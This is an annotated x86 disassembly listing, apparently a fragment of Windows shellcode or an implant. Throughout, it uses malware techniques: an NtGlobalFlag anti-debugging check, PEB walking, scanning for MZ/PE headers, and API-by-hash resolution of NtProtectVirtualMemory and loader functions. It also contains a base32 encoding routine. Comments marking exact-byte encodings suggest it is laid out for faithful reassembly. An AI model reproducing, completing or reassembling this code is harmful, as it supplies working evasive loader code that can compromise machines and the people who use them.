00001e3b: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001e43: c7 04 24 ff ff ff ff       mov dword ptr [esp], 0xffffffff
; --- wait logic: WaitForSingleObject((HANDLE)-1, 0) [stack args -1, 0, 0] (non-blocking wait variant) ---
00001e4a: ff 94 24 10 01 00 00       call dword ptr [esp + 0x110]
00001e51: 83 ec 0c                   sub esp, 0xc
00001e54: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001e5b: ff 94 24 1c 01 00 00       call dword ptr [esp + 0x11c]
00001e62: 83 ec 04                   sub esp, 4
00001e65: 83 c4 7c                   add esp, 0x7c
00001e68: 5b                         pop ebx
00001e69: 5e                         pop esi
00001e6a: 5f                         pop edi
00001e6b: 5d                         pop ebp
00001e6c: c3                         ret
00001e6d: 90                         nop
00001e6e: 90                         nop
00001e6f: 90                         nop
00001e70: 57                         push edi
00001e71: 31 c0                      xor eax, eax
00001e73: b9 45 00 00 00             mov ecx, 0x45
00001e78: 56                         push esi
00001e79: 81 ec 44 02 00 00          sub esp, 0x244
00001e7f: 8d b4 24 2c 01 00 00       lea esi, [esp + 0x12c]
00001e86: 89 f7                      mov edi, esi
00001e88: f3 ab                      rep stosd dword ptr es:[edi], eax
00001e8a: 64 8b 15 30 00 00 00       mov edx, dword ptr fs:[0x30]
00001e91: 0f b6 42 68                movzx eax, byte ptr [edx + 0x68]
00001e95: 83 e0 70                   and eax, 0x70
00001e98: 3c 70                      cmp al, 0x70
00001e9a: 0f 84 c0 01 00 00          je 0x2060
00001ea0: 8b 42 0c                   mov eax, dword ptr [edx + 0xc]
00001ea3: eb 06                      jmp 0x1eab
00001ea5: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001ea8: 83 e8 01                   sub eax, 1
00001eab: 66 81 38 4d 5a             cmp word ptr [eax], 0x5a4d   ; literal "MZ"
00001eb0: 75 f6                      jne 0x1ea8
00001eb2: 8b 50 3c                   mov edx, dword ptr [eax + 0x3c]
00001eb5: 8d 4a c0                   lea ecx, [edx - 0x40]
00001eb8: 81 f9 bf 03 00 00          cmp ecx, 0x3bf
00001ebe: 77 e8                      ja 0x1ea8
00001ec0: 81 3c 10 50 45 00 00       cmp dword ptr [eax + edx], 0x4550
00001ec7: 75 df                      jne 0x1ea8
00001ec9: 89 34 24                   mov dword ptr [esp], esi
00001ecc: 89 44 24 08                mov dword ptr [esp + 8], eax
00001ed0: c7 44 24 04 cb 8e d3 7c    mov dword ptr [esp + 4], 0x7cd38ecb   ; API hash 0x7cd38ecb -> RtlFreeHeap
00001ed8: 89 84 24 a0 01 00 00       mov dword ptr [esp + 0x1a0], eax
00001edf: e8 2c e5 ff ff             call 0x410
00001ee4: 89 34 24                   mov dword ptr [esp], esi
00001ee7: 89 84 24 c4 01 00 00       mov dword ptr [esp + 0x1c4], eax
00001eee: 8b 84 24 a0 01 00 00       mov eax, dword ptr [esp + 0x1a0]
00001ef5: c7 44 24 04 3a c3 6e 5a    mov dword ptr [esp + 4], 0x5a6ec33a   ; API hash 0x5a6ec33a -> sprintf
00001efd: 89 44 24 08                mov dword ptr [esp + 8], eax
00001f01: e8 0a e5 ff ff             call 0x410
00001f06: 89 34 24                   mov dword ptr [esp], esi
00001f09: 89 84 24 b4 01 00 00       mov dword ptr [esp + 0x1b4], eax
00001f10: 8b 84 24 a0 01 00 00       mov eax, dword ptr [esp + 0x1a0]
00001f17: c7 44 24 04 10 39 1f ce    mov dword ptr [esp + 4], 0xce1f3910   ; API hash 0xce1f3910 -> NtProtectVirtualMemory
00001f1f: 89 44 24 08                mov dword ptr [esp + 8], eax
00001f23: e8 e8 e4 ff ff             call 0x410
00001f28: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00001f30: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001f38: 89 04 24                   mov dword ptr [esp], eax
00001f3b: 89 84 24 cc 01 00 00       mov dword ptr [esp + 0x1cc], eax
00001f42: e8 e9 e8 ff ff             call 0x830
00001f47: 66 89 84 24 e6 01 00 00    mov word ptr [esp + 0x1e6], ax
00001f4f: 8b 84 24 cc 01 00 00       mov eax, dword ptr [esp + 0x1cc]
00001f56: 89 04 24                   mov dword ptr [esp], eax
00001f59: e8 f2 e6 ff ff             call 0x650
00001f5e: 89 34 24                   mov dword ptr [esp], esi
00001f61: 89 84 24 f4 01 00 00       mov dword ptr [esp + 0x1f4], eax
00001f68: 8b 84 24 a0 01 00 00       mov eax, dword ptr [esp + 0x1a0]
00001f6f: c7 44 24 04 4c 6c 1b 45    mov dword ptr [esp + 4], 0x451b6c4c   ; API hash 0x451b6c4c -> LdrGetDllHandleEx
00001f77: 89 44 24 08                mov dword ptr [esp + 8], eax
00001f7b: e8 90 e4 ff ff             call 0x410
00001f80: 89 34 24                   mov dword ptr [esp], esi
00001f83: 89 84 24 d4 01 00 00       mov dword ptr [esp + 0x1d4], eax
00001f8a: 8b 84 24 a0 01 00 00       mov eax, dword ptr [esp + 0x1a0]
00001f91: c7 44 24 04 25 f8 e6 12    mov dword ptr [esp + 4], 0x12e6f825   ; API hash 0x12e6f825 -> LdrGetProcedureAddress
00001f99: 89 44 24 08                mov dword ptr [esp + 8], eax
00001f9d: e8 6e e4 ff ff             call 0x410
00001fa2: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00001faa: c7 44 24 04 5a 3d 6e fe    mov dword ptr [esp + 4], 0xfe6e3d5a   ; module-name hash 0xfe6e3d5a -> kernel32.dll
00001fb2: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001fb9: 89 84 24 d0 01 00 00       mov dword ptr [esp + 0x1d0], eax
00001fc0: c7 84 24 24 01 00 00 00 00 00 00 mov dword ptr [esp + 0x124], 0
00001fcb: c7 84 24 28 01 00 00 00 00 00 00 mov dword ptr [esp + 0x128], 0
00001fd6: e8 55 e5 ff ff             call 0x530
00001fdb: 89 04 24                   mov dword ptr [esp], eax
00001fde: 89 84 24 28 01 00 00       mov dword ptr [esp + 0x128], eax
00001fe5: e8 f6 05 00 00             call 0x25e0
00001fea: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00001ff2: 01 c0                      add eax, eax
00001ff4: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001ffc: 66 89 84 24 24 01 00 00    mov word ptr [esp + 0x124], ax
00002004: 83 c0 02                   add eax, 2
00002007: 66 89 84 24 26 01 00 00    mov word ptr [esp + 0x126], ax
0000200f: 8d 84 24 a4 01 00 00       lea eax, [esp + 0x1a4]
00002016: 89 44 24 10                mov dword ptr [esp + 0x10], eax
0000201a: 8d 84 24 24 01 00 00       lea eax, [esp + 0x124]
00002021: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00002025: c7 04 24 01 00 00 00       mov dword ptr [esp], 1
0000202c: ff 94 24 d4 01 00 00       call dword ptr [esp + 0x1d4]
00002033: b9 45 00 00 00             mov ecx, 0x45
00002038: 83 ec 14                   sub esp, 0x14
0000203b: 8b 84 24 54 02 00 00       mov eax, dword ptr [esp + 0x254]
00002042: 89 e7                      mov edi, esp
00002044: 89 84 24 18 01 00 00       mov dword ptr [esp + 0x118], eax
0000204b: 8b 84 24 50 02 00 00       mov eax, dword ptr [esp + 0x250]
00002052: 89 84 24 14 01 00 00       mov dword ptr [esp + 0x114], eax
00002059: f3 a5                      rep movsd dword ptr es:[edi], dword ptr [esi]
0000205b: e8 a0 f1 ff ff             call 0x1200
00002060: 81 c4 44 02 00 00          add esp, 0x244
00002066: 5e                         pop esi
00002067: 5f                         pop edi
00002068: c3                         ret
00002069: 90                         nop
0000206a: 90                         nop
0000206b: 90                         nop
0000206c: 90                         nop
0000206d: 90                         nop
0000206e: 90                         nop
0000206f: 90                         nop
00002070: 8b 54 24 04                mov edx, dword ptr [esp + 4]
00002074: 85 d2                      test edx, edx
00002076: 74 28                      je 0x20a0
00002078: 0f be 02                   movsx eax, byte ptr [edx]
0000207b: 31 c9                      xor ecx, ecx
0000207d: 83 e8 30                   sub eax, 0x30
00002080: 83 f8 09                   cmp eax, 9
00002083: 77 17                      ja 0x209c
00002085: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002088: 8d 0c 89                   lea ecx, [ecx + ecx*4]
0000208b: 83 c2 01                   add edx, 1
0000208e: 8d 0c 48                   lea ecx, [eax + ecx*2]
00002091: 0f be 02                   movsx eax, byte ptr [edx]
00002094: 83 e8 30                   sub eax, 0x30
00002097: 83 f8 09                   cmp eax, 9
0000209a: 76 ec                      jbe 0x2088
0000209c: 89 c8                      mov eax, ecx
0000209e: c3                         ret
0000209f: 90                         nop
000020a0: 31 c9                      xor ecx, ecx
000020a2: 89 c8                      mov eax, ecx
000020a4: c3                         ret
000020a5: 90                         nop
000020a6: 90                         nop
000020a7: 90                         nop
000020a8: 90                         nop
000020a9: 90                         nop
000020aa: 90                         nop
000020ab: 90                         nop
000020ac: 90                         nop
000020ad: 90                         nop
000020ae: 90                         nop
000020af: 90                         nop
000020b0: 55                         push ebp
000020b1: 57                         push edi
000020b2: 56                         push esi
000020b3: 53                         push ebx
000020b4: 83 ec 3c                   sub esp, 0x3c
000020b7: 8b 5c 24 50                mov ebx, dword ptr [esp + 0x50]
000020bb: 8b 74 24 54                mov esi, dword ptr [esp + 0x54]
000020bf: 8d 6c 24 2c                lea ebp, [esp + 0x2c]
000020c3: c7 44 24 18 00 00 00 00    mov dword ptr [esp + 0x18], 0
000020cb: 8b 7c 24 58                mov edi, dword ptr [esp + 0x58]
000020cf: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
000020d7: 89 6c 24 10                mov dword ptr [esp + 0x10], ebp
000020db: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
000020e3: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
000020eb: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000020f3: 89 34 24                   mov dword ptr [esp], esi
000020f6: ff 93 0c 01 00 00          call dword ptr [ebx + 0x10c]
000020fc: 83 ec 1c                   sub esp, 0x1c
000020ff: 8b 44 24 2c                mov eax, dword ptr [esp + 0x2c]
00002103: 64 8b 15 18 00 00 00       mov edx, dword ptr fs:[0x18]
0000210a: 83 c0 01                   add eax, 1
0000210d: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00002115: 89 44 24 08                mov dword ptr [esp + 8], eax
00002119: 8b 42 30                   mov eax, dword ptr [edx + 0x30]
0000211c: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
0000211f: 89 04 24                   mov dword ptr [esp], eax
00002122: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
00002128: 89 07                      mov dword ptr [edi], eax
0000212a: 83 ec 0c                   sub esp, 0xc
0000212d: 85 c0                      test eax, eax
0000212f: 74 7f                      je 0x21b0
00002131: 89 34 24                   mov dword ptr [esp], esi
00002134: c7 44 24 18 00 00 00 00    mov dword ptr [esp + 0x18], 0
0000213c: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
00002144: 89 6c 24 10                mov dword ptr [esp + 0x10], ebp
00002148: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000214c: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00002154: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000215c: ff 93 0c 01 00 00          call dword ptr [ebx + 0x10c]
00002162: 83 ec 1c                   sub esp, 0x1c
00002165: 89 c6                      mov esi, eax
00002167: 85 c0                      test eax, eax
00002169: 75 35                      jne 0x21a0
0000216b: 8b 17                      mov edx, dword ptr [edi]
0000216d: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00002173: 89 54 24 08                mov dword ptr [esp + 8], edx
00002177: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000217f: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00002182: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00002185: 89 04 24                   mov dword ptr [esp], eax
00002188: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
0000218e: 89 f0                      mov eax, esi
00002190: 83 ec 0c                   sub esp, 0xc
00002193: 83 c4 3c                   add esp, 0x3c
00002196: 5b                         pop ebx
00002197: 5e                         pop esi
00002198: 5f                         pop edi
00002199: 5d                         pop ebp
0000219a: c3                         ret
0000219b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000219f: 90                         nop
000021a0: 8b 74 24 2c                mov esi, dword ptr [esp + 0x2c]
000021a4: 83 c4 3c                   add esp, 0x3c
000021a7: 5b                         pop ebx
000021a8: 89 f0                      mov eax, esi
000021aa: 5e                         pop esi
000021ab: 5f                         pop edi
000021ac: 5d                         pop ebp
000021ad: c3                         ret
000021ae: 66 90                      nop   ; GAS-encoding override (exact bytes)
000021b0: 83 c4 3c                   add esp, 0x3c
000021b3: be 7a 00 00 00             mov esi, 0x7a
000021b8: 5b                         pop ebx
000021b9: 89 f0                      mov eax, esi
000021bb: 5e                         pop esi
000021bc: 5f                         pop edi
000021bd: 5d                         pop ebp
000021be: c3                         ret
000021bf: 90                         nop
000021c0: 55                         push ebp
000021c1: 57                         push edi
000021c2: 56                         push esi
000021c3: 53                         push ebx
000021c4: 83 ec 5c                   sub esp, 0x5c
000021c7: 8b 54 24 78                mov edx, dword ptr [esp + 0x78]
000021cb: c7 44 24 2f 41 42 43 44    mov dword ptr [esp + 0x2f], 0x44434241   ; literal "ABCD"
000021d3: c7 44 24 33 45 46 47 48    mov dword ptr [esp + 0x33], 0x48474645   ; literal "EFGH"
000021db: 01 d2                      add edx, edx
000021dd: c7 44 24 37 49 4a 4b 4c    mov dword ptr [esp + 0x37], 0x4c4b4a49   ; literal "IJKL"
000021e5: c7 44 24 3b 4d 4e 4f 50    mov dword ptr [esp + 0x3b], 0x504f4e4d   ; literal "MNOP"
000021ed: c7 44 24 3f 51 52 53 54    mov dword ptr [esp + 0x3f], 0x54535251   ; literal "QRST"
000021f5: c7 44 24 43 55 56 57 58    mov dword ptr [esp + 0x43], 0x58575655   ; literal "UVWX"
000021fd: c7 44 24 47 59 5a 32 33    mov dword ptr [esp + 0x47], 0x33325a59   ; literal "YZ23"
00002205: c7 44 24 4b 34 35 36 37    mov dword ptr [esp + 0x4b], 0x37363534   ; literal "4567"
0000220d: c6 44 24 4f 00             mov byte ptr [esp + 0x4f], 0
00002212: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00002218: 89 54 24 08                mov dword ptr [esp + 8], edx
0000221c: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00002224: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00002227: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
0000222a: 89 04 24                   mov dword ptr [esp], eax
0000222d: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
00002231: ff 90 90 00 00 00          call dword ptr [eax + 0x90]
00002237: 83 ec 0c                   sub esp, 0xc
0000223a: 89 c5                      mov ebp, eax
0000223c: 8b 44 24 7c                mov eax, dword ptr [esp + 0x7c]
00002240: 89 28                      mov dword ptr [eax], ebp
00002242: 8b 44 24 78                mov eax, dword ptr [esp + 0x78]
00002246: 85 c0                      test eax, eax
00002248: 0f 84 ef 00 00 00          je 0x233d
0000224e: c7 44 24 10 00 00 00 00    mov dword ptr [esp + 0x10], 0
00002256: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
0000225e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002260: 8b 44 24 78                mov eax, dword ptr [esp + 0x78]
00002264: 2b 44 24 10                sub eax, dword ptr [esp + 0x10]
00002268: bf 05 00 00 00             mov edi, 5
0000226d: 83 f8 05                   cmp eax, 5
00002270: 0f 46 f8                   cmovbe edi, eax
00002273: 31 d2                      xor edx, edx
00002275: 8d 47 ff                   lea eax, [edi - 1]
00002278: 89 7c 24 18                mov dword ptr [esp + 0x18], edi
0000227c: 89 44 24 1c                mov dword ptr [esp + 0x1c], eax
00002280: eb 2e                      jmp 0x22b0
00002282: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002288: 89 d9                      mov ecx, ebx
0000228a: d3 f8                      sar eax, cl
0000228c: 89 c1                      mov ecx, eax
0000228e: 89 c8                      mov eax, ecx
00002290: 8b 7c 24 14                mov edi, dword ptr [esp + 0x14]
00002294: 01 d5                      add ebp, edx
00002296: 83 c2 01                   add edx, 1
00002299: 83 e0 1f                   and eax, 0x1f
0000229c: 0f b6 44 04 2f             movzx eax, byte ptr [esp + eax + 0x2f]
000022a1: 88 44 3d 00                mov byte ptr [ebp + edi], al
000022a5: 83 fa 08                   cmp edx, 8
000022a8: 74 74                      je 0x231e
000022aa: 8b 44 24 7c                mov eax, dword ptr [esp + 0x7c]
000022ae: 8b 28                      mov ebp, dword ptr [eax]
000022b0: 8d 0c 92                   lea ecx, [edx + edx*4]
000022b3: bb 03 00 00 00             mov ebx, 3
000022b8: 89 ce                      mov esi, ecx
000022ba: 83 e1 07                   and ecx, 7
000022bd: c1 fe 03                   sar esi, 3
000022c0: 29 cb                      sub ebx, ecx
000022c2: 39 74 24 18                cmp dword ptr [esp + 0x18], esi
000022c6: 7e 38                      jle 0x2300
000022c8: 8b 44 24 10                mov eax, dword ptr [esp + 0x10]
000022cc: 8d 3c 06                   lea edi, [esi + eax]
000022cf: 8b 44 24 74                mov eax, dword ptr [esp + 0x74]
000022d3: 0f b6 04 38                movzx eax, byte ptr [eax + edi]
000022d7: 85 db                      test ebx, ebx
000022d9: 7f ad                      jg 0x2288
000022db: 83 e9 03                   sub ecx, 3
000022de: d3 e0                      shl eax, cl
000022e0: 89 c1                      mov ecx, eax
000022e2: 85 db                      test ebx, ebx
000022e4: 74 a8                      je 0x228e
000022e6: 39 74 24 1c                cmp dword ptr [esp + 0x1c], esi
000022ea: 7e a2                      jle 0x228e
000022ec: 8b 74 24 74                mov esi, dword ptr [esp + 0x74]
000022f0: 8d 4b 08                   lea ecx, [ebx + 8]
000022f3: 0f b6 74 3e 01             movzx esi, byte ptr [esi + edi + 1]
000022f8: d3 fe                      sar esi, cl
000022fa: 89 f1                      mov ecx, esi
000022fc: 09 c1                      or ecx, eax
000022fe: eb 8e                      jmp 0x228e
00002300: 8b 7c 24 14                mov edi, dword ptr [esp + 0x14]
00002304: 8b 4c 24 7c                mov ecx, dword ptr [esp + 0x7c]
00002308: 8d 04 17                   lea eax, [edi + edx]
0000230b: 8d 57 08                   lea edx, [edi + 8]
0000230e: eb 02                      jmp 0x2312
00002310: 8b 29                      mov ebp, dword ptr [ecx]
00002312: c6 44 05 00 3d             mov byte ptr [ebp + eax], 0x3d
00002317: 83 c0 01                   add eax, 1
0000231a: 39 c2                      cmp edx, eax
0000231c: 75 f2                      jne 0x2310
0000231e: 83 44 24 10 05             add dword ptr [esp + 0x10], 5
00002323: 8b 44 24 10                mov eax, dword ptr [esp + 0x10]
00002327: 83 44 24 14 08             add dword ptr [esp + 0x14], 8
0000232c: 39 44 24 78                cmp dword ptr [esp + 0x78], eax
00002330: 76 13                      jbe 0x2345
00002332: 8b 44 24 7c                mov eax, dword ptr [esp + 0x7c]
00002336: 8b 28                      mov ebp, dword ptr [eax]
00002338: e9 23 ff ff ff             jmp 0x2260
0000233d: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
00002345: 8b 44 24 14                mov eax, dword ptr [esp + 0x14]
00002349: 83 c4 5c                   add esp, 0x5c
0000234c: 5b                         pop ebx
0000234d: 5e                         pop esi
0000234e: 5f                         pop edi
0000234f: 5d                         pop ebp
00002350: c3                         ret
00002351: 90                         nop
00002352: 90                         nop
00002353: 90                         nop
00002354: 90                         nop
00002355: 90                         nop
00002356: 90                         nop
00002357: 90                         nop
00002358: 90                         nop
00002359: 90                         nop
0000235a: 90                         nop
0000235b: 90                         nop
0000235c: 90                         nop
0000235d: 90                         nop
0000235e: 90                         nop
0000235f: 90                         nop
00002360: 55                         push ebp
00002361: 57                         push edi
00002362: 56                         push esi
00002363: 53                         push ebx
00002364: 83 ec 3c                   sub esp, 0x3c
00002367: 8b 5c 24 50                mov ebx, dword ptr [esp + 0x50]
0000236b: 8b 74 24 54                mov esi, dword ptr [esp + 0x54]
0000236f: 8d 6c 24 2c                lea ebp, [esp + 0x2c]
00002373: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
0000237b: 8b 7c 24 58                mov edi, dword ptr [esp + 0x58]
0000237f: 89 6c 24 10                mov dword ptr [esp + 0x10], ebp
00002383: c7 44 24 08 01 00 00 40    mov dword ptr [esp + 8], 0x40000001
0000238b: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000238f: 89 34 24                   mov dword ptr [esp], esi
00002392: ff 93 10 01 00 00          call dword ptr [ebx + 0x110]
00002398: 83 ec 14                   sub esp, 0x14
0000239b: 8b 44 24 2c                mov eax, dword ptr [esp + 0x2c]
0000239f: 64 8b 0d 18 00 00 00       mov ecx, dword ptr fs:[0x18]
000023a6: 83 c0 01                   add eax, 1
000023a9: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
000023b1: 89 44 24 08                mov dword ptr [esp + 8], eax
000023b5: 8b 41 30                   mov eax, dword ptr [ecx + 0x30]
000023b8: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000023bb: 89 04 24                   mov dword ptr [esp], eax
000023be: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
000023c4: 83 ec 0c                   sub esp, 0xc
000023c7: 8b 54 24 5c                mov edx, dword ptr [esp + 0x5c]
000023cb: 89 02                      mov dword ptr [edx], eax
000023cd: 85 c0                      test eax, eax
000023cf: 74 6f                      je 0x2440
000023d1: 89 34 24                   mov dword ptr [esp], esi
000023d4: 89 6c 24 10                mov dword ptr [esp + 0x10], ebp
000023d8: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000023dc: c7 44 24 08 01 00 00 40    mov dword ptr [esp + 8], 0x40000001
000023e4: 89 7c 24 04                mov dword ptr [esp + 4], edi
000023e8: ff 93 10 01 00 00          call dword ptr [ebx + 0x110]
000023ee: 83 ec 14                   sub esp, 0x14
000023f1: 89 c6                      mov esi, eax
000023f3: 85 c0                      test eax, eax
000023f5: 75 39                      jne 0x2430
000023f7: 8b 4c 24 5c                mov ecx, dword ptr [esp + 0x5c]
000023fb: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00002401: 8b 11                      mov edx, dword ptr [ecx]
00002403: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000240b: 89 54 24 08                mov dword ptr [esp + 8], edx
0000240f: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00002412: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00002415: 89 04 24                   mov dword ptr [esp], eax
00002418: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
0000241e: 89 f0                      mov eax, esi
00002420: 83 ec 0c                   sub esp, 0xc
00002423: 83 c4 3c                   add esp, 0x3c
00002426: 5b                         pop ebx
00002427: 5e                         pop esi
00002428: 5f                         pop edi
00002429: 5d                         pop ebp
0000242a: c3                         ret
0000242b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000242f: 90                         nop
00002430: 83 c4 3c                   add esp, 0x3c
00002433: be 01 00 00 00             mov esi, 1
00002438: 5b                         pop ebx
00002439: 89 f0                      mov eax, esi
0000243b: 5e                         pop esi
0000243c: 5f                         pop edi
0000243d: 5d                         pop ebp
0000243e: c3                         ret
0000243f: 90                         nop
00002440: 83 c4 3c                   add esp, 0x3c
00002443: be 7a 00 00 00             mov esi, 0x7a
00002448: 5b                         pop ebx
00002449: 89 f0                      mov eax, esi
0000244b: 5e                         pop esi
0000244c: 5f                         pop edi
0000244d: 5d                         pop ebp
0000244e: c3                         ret
0000244f: 90                         nop
00002450: 57                         push edi
00002451: 56                         push esi
00002452: 8b 44 24 0c                mov eax, dword ptr [esp + 0xc]
00002456: 8b 74 24 10                mov esi, dword ptr [esp + 0x10]
0000245a: 8b 4c 24 14                mov ecx, dword ptr [esp + 0x14]
0000245e: 85 c0                      test eax, eax
00002460: 74 1e                      je 0x2480
00002462: 85 f6                      test esi, esi
00002464: 74 1a                      je 0x2480
00002466: 8d 14 08                   lea edx, [eax + ecx]
00002469: 89 c7                      mov edi, eax
0000246b: 85 c9                      test ecx, ecx
0000246d: 74 06                      je 0x2475
0000246f: 90                         nop
00002470: a4                         movsb byte ptr es:[edi], byte ptr [esi]
00002471: 39 d7                      cmp edi, edx
00002473: 75 fb                      jne 0x2470
00002475: 5e                         pop esi
00002476: 5f                         pop edi
00002477: c3                         ret
00002478: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000247f: 90                         nop
00002480: 31 c0                      xor eax, eax
00002482: 5e                         pop esi
00002483: 5f                         pop edi
00002484: c3                         ret
00002485: 90                         nop
00002486: 90                         nop
00002487: 90                         nop
00002488: 90                         nop
00002489: 90                         nop
0000248a: 90                         nop
0000248b: 90                         nop
0000248c: 90                         nop
0000248d: 90                         nop
0000248e: 90                         nop
0000248f: 90                         nop
00002490: 57                         push edi
00002491: 56                         push esi
00002492: 53                         push ebx
00002493: 8b 4c 24 10                mov ecx, dword ptr [esp + 0x10]
00002497: 8b 74 24 14                mov esi, dword ptr [esp + 0x14]
0000249b: 85 c9                      test ecx, ecx
0000249d: 74 33                      je 0x24d2
0000249f: 85 f6                      test esi, esi
000024a1: 74 2f                      je 0x24d2
000024a3: 89 f0                      mov eax, esi
000024a5: e8 a6 00 00 00             call 0x2550
000024aa: 89 c3                      mov ebx, eax
000024ac: 89 c8                      mov eax, ecx
000024ae: e8 9d 00 00 00             call 0x2550
000024b3: 8d 3c 01                   lea edi, [ecx + eax]
000024b6: 85 db                      test ebx, ebx
000024b8: 74 15                      je 0x24cf
000024ba: 8d 04 1e                   lea eax, [esi + ebx]
000024bd: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024c0: a4                         movsb byte ptr es:[edi], byte ptr [esi]
000024c1: 39 c6                      cmp esi, eax
000024c3: 75 fb                      jne 0x24c0
000024c5: 89 c8                      mov eax, ecx
000024c7: e8 84 00 00 00             call 0x2550
000024cc: 8d 3c 01                   lea edi, [ecx + eax]
000024cf: c6 07 00                   mov byte ptr [edi], 0
000024d2: 5b                         pop ebx
000024d3: 5e                         pop esi
000024d4: 5f                         pop edi
000024d5: c3                         ret
000024d6: 90                         nop
000024d7: 90                         nop
000024d8: 90                         nop
000024d9: 90                         nop
000024da: 90                         nop
000024db: 90                         nop
000024dc: 90                         nop
000024dd: 90                         nop
000024de: 90                         nop
000024df: 90                         nop
000024e0: 56                         push esi
000024e1: 53                         push ebx
000024e2: 8b 5c 24 0c                mov ebx, dword ptr [esp + 0xc]
000024e6: 8b 74 24 10                mov esi, dword ptr [esp + 0x10]
000024ea: 85 db                      test ebx, ebx
000024ec: 74 3a                      je 0x2528
000024ee: 85 f6                      test esi, esi
000024f0: 74 36                      je 0x2528
000024f2: 31 c0                      xor eax, eax
000024f4: eb 11                      jmp 0x2507
000024f6: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024fd: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002500: 83 c0 01                   add eax, 1
00002503: 38 ca                      cmp dl, cl
00002505: 75 19                      jne 0x2520
00002507: 0f b6 14 03                movzx edx, byte ptr [ebx + eax]
0000250b: 0f b6 0c 06                movzx ecx, byte ptr [esi + eax]
0000250f: 84 d2                      test dl, dl
00002511: 75 ed                      jne 0x2500
00002513: 0f b6 c1                   movzx eax, cl
00002516: f7 d8                      neg eax
00002518: 5b                         pop ebx
00002519: 5e                         pop esi
0000251a: c3                         ret
0000251b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000251f: 90                         nop
00002520: 0f b6 c2                   movzx eax, dl
00002523: 5b                         pop ebx
00002524: 5e                         pop esi
00002525: 29 c8                      sub eax, ecx
00002527: c3                         ret
00002528: b8 ff ff ff ff             mov eax, 0xffffffff
0000252d: eb e9                      jmp 0x2518
0000252f: 90                         nop
00002530: 8b 44 24 04                mov eax, dword ptr [esp + 4]
00002534: 85 c0                      test eax, eax
00002536: 74 08                      je 0x2540
00002538: e9 13 00 00 00             jmp 0x2550   ; GAS-encoding override (exact bytes)
0000253d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002540: 31 c0                      xor eax, eax
00002542: c3                         ret
00002543: 90                         nop
00002544: 90                         nop
00002545: 90                         nop
00002546: 90                         nop
00002547: 90                         nop
00002548: 90                         nop
00002549: 90                         nop
0000254a: 90                         nop
0000254b: 90                         nop
0000254c: 90                         nop
0000254d: 90                         nop
0000254e: 90                         nop
0000254f: 90                         nop
00002550: 89 c2                      mov edx, eax
00002552: 31 c0                      xor eax, eax
00002554: 80 3a 00                   cmp byte ptr [edx], 0
00002557: 74 17                      je 0x2570
00002559: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002560: 83 c0 01                   add eax, 1
00002563: 80 3c 02 00                cmp byte ptr [edx + eax], 0
00002567: 75 f7                      jne 0x2560
00002569: c3                         ret
0000256a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002570: c3                         ret
00002571: 90                         nop
00002572: 90                         nop
00002573: 90                         nop
00002574: 90                         nop
00002575: 90                         nop
00002576: 90                         nop
00002577: 90                         nop
00002578: 90                         nop
00002579: 90                         nop
0000257a: 90                         nop
0000257b: 90                         nop
0000257c: 90                         nop
